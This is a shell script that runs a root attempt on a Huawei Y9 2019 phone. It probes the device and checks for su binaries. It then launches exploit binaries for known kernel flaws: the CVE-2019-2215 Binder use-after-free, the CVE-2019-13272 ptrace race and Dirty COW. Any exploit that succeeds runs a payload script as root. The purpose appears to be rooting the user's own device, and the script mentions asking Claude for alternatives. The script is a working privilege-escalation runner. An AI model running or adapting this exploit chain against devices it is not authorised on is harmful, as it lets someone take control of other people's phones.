#!/system/bin/sh
# run-all.sh — Master root attempt runner for Huawei Y9 2019
# Push entire root-helper/ to /data/local/tmp/ then run:
#   adb shell sh /data/local/tmp/root-helper/run-all.sh [erecovery-image]

DIR="$(cd "$(dirname "$0")" && pwd)"
BIN="$DIR/bin"
ERECOVERY_IMG="${1:-}"

echo "============================================"
echo "  Y9 Root Helper — Kernel 4.9.148 aarch64"
echo "============================================"
echo "Date:   $(date)"
echo "Kernel: $(uname -r)"
echo "Arch:   $(uname -m)"
echo "UID:    $(id)"
echo "SELinux: $(getenforce 2>/dev/null || echo unknown)"
echo "Patch:  $(getprop ro.build.version.security_patch 2>/dev/null)"
echo ""

# Already root?
if [ "$(id -u)" -eq 0 ]; then
    echo "[!] Already root!"
    if [ -n "$ERECOVERY_IMG" ]; then
        sh "$DIR/payload.sh" "$ERECOVERY_IMG"
    else
        echo "Run: sh $DIR/payload.sh <image>"
    fi
    exit 0
fi

# Phase 1: Probe
echo "============================================"
echo "  PHASE 1: Probe for root paths"
echo "============================================"
if [ -f "$DIR/probe.sh" ]; then
    sh "$DIR/probe.sh" 2>&1 | tee /data/local/tmp/root-probe.log
    echo ""
    echo "Probe log saved to /data/local/tmp/root-probe.log"
else
    echo "[!] probe.sh not found, skipping"
fi

# Quick su check
for SU in su /system/xbin/su /system/bin/su /sbin/su /data/local/tmp/su /data/adb/su; do
    if command -v "$SU" >/dev/null 2>&1 || [ -x "$SU" ]; then
        echo ""
        echo "[+] Found su: $SU"
        echo "[*] Attempting su root..."
        if "$SU" -c "id" 2>/dev/null | grep -q "uid=0"; then
            echo "[+] su works!"
            if [ -n "$ERECOVERY_IMG" ]; then
                "$SU" -c "sh $DIR/payload.sh $ERECOVERY_IMG"
            else
                echo "Run: $SU -c \"sh $DIR/payload.sh <image>\""
            fi
            exit 0
        fi
    fi
done

# Phase 2: Exploit attempts
echo ""
echo "============================================"
echo "  PHASE 2: Exploit attempts"
echo "============================================"
echo ""
echo "WARNING: These may crash/reboot the phone."
echo "         Each runs in a subprocess."
echo ""

GOT_ROOT=false

try_exploit() {
    local name="$1"
    local binary="$2"
    shift 2
    local args="$*"

    echo "--------------------------------------------"
    echo "[*] Trying: $name"
    echo "--------------------------------------------"

    if [ ! -x "$binary" ]; then
        chmod 755 "$binary" 2>/dev/null
    fi
    if [ ! -x "$binary" ]; then
        echo "[-] Binary not found or not executable: $binary"
        return 1
    fi

    # Probe first
    echo "[*] Probing..."
    "$binary" --probe 2>&1 || true
    echo ""

    # Exploit
    echo "[*] Exploiting..."
    if [ -n "$ERECOVERY_IMG" ]; then
        "$binary" --exploit sh "$DIR/payload.sh" "$ERECOVERY_IMG" 2>&1
    else
        "$binary" --exploit /system/bin/sh 2>&1
    fi
    RET=$?
    if [ $RET -eq 0 ]; then
        echo "[+] $name: SUCCESS"
        GOT_ROOT=true
        return 0
    else
        echo "[-] $name: failed (exit $RET)"
        return 1
    fi
}

# CVE-2019-2215: Binder UAF (most likely to work on 4.9)
try_exploit "CVE-2019-2215 Binder UAF" "$BIN/binder_uaf" || true

# CVE-2019-13272: ptrace TRACEME (4.9.148 is in vulnerable range)
try_exploit "CVE-2019-13272 ptrace race" "$BIN/ptrace_race" || true

# CVE-2016-5195: Dirty COW (long shot, likely patched)
try_exploit "CVE-2016-5195 Dirty COW" "$BIN/dirtycow" || true

echo ""
echo "============================================"
echo "  RESULTS"
echo "============================================"

if $GOT_ROOT; then
    echo "[+] ROOT OBTAINED"
else
    echo "[-] No exploit succeeded."
    echo ""
    echo "Alternatives:"
    echo "  1. Build a kernel with built-in root (ask Claude)"
    echo "  2. Try Magisk patching with correct boot image format"
    echo "  3. Use testpoint to reflash with rooted firmware"
    echo ""
    echo "Check probe log: /data/local/tmp/root-probe.log"
fi
